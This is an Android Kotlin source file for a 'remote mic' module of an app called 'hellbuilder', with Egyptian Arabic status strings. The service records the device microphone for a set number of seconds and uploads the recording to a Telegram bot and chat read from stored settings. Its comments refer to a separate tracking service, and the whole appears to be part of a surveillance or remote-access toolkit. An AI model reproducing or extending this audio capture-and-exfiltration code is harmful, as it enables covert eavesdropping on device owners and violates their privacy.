package com.hellbuilder.app.modules.remotemic

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import com.hellbuilder.app.NativeCapture
import com.hellbuilder.app.R
import com.hellbuilder.app.Telegram

// This module's own foreground service, in its own process: recording the
// microphone can fail (permission revoked, recorder busy) without touching the
// tracking service or the app.
class MicService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val seconds = intent?.getIntExtra("seconds", 10) ?: 10
        createChannel()
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ServiceCompat.startForeground(this, 51, notification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            } else {
                startForeground(51, notification())
            }
        } catch (e: Exception) {
            markError(e.message ?: "مش قادر أشغل خدمة المايك")
            stopSelf()
            return START_NOT_STICKY
        }
        Thread {
            val prefs = getSharedPreferences("hell", MODE_PRIVATE)
            val token = prefs.getString("bot_token", "") ?: ""
            val chat = prefs.getString("bot_chat", "") ?: ""
            val t = Telegram(token, chat)
            if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
                t.sendText("مفيش صلاحية المايك.")
            } else {
                val f = NativeCapture.audio(this, seconds)
                if (f == null) {
                    markError("التسجيل فشل")
                    t.sendText("التسجيل فشل.")
                } else {
                    val size = f.length()
                    var sent = false
                    try {
                        sent = t.sendFile("audio", f, "تسجيل $seconds ثانية")
                    } finally {
                        f.delete()
                    }
                    // Local proof: the tab shows this even when no bot is set up.
                    getSharedPreferences("hell", MODE_PRIVATE).edit()
                        .putString("module_config_last_mic", "{\"ts\":" + System.currentTimeMillis() +
                            ",\"seconds\":" + seconds + ",\"bytes\":" + size + ",\"sent\":" + sent + "}")
                        .apply()
                    if (!sent) markError("التسجيل اتسجل بس مفيش بوت يبعته")
                }
            }
            stopSelf()
        }.start()
        return START_NOT_STICKY
    }

    private fun markError(msg: String) {
        getSharedPreferences("hell", MODE_PRIVATE).edit().putString("module_error_remotemic", msg).apply()
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(NotificationChannel("hell_mic", "تسجيل الصوت", NotificationManager.IMPORTANCE_LOW))
        }
    }

    private fun notification(): Notification =
        NotificationCompat.Builder(this, "hell_mic")
            .setSmallIcon(android.R.drawable.ic_btn_speak_now)
            .setContentTitle(getString(R.string.app_name))
            .setContentText("بيسجل صوت")
            .setOngoing(true)
            .build()
}
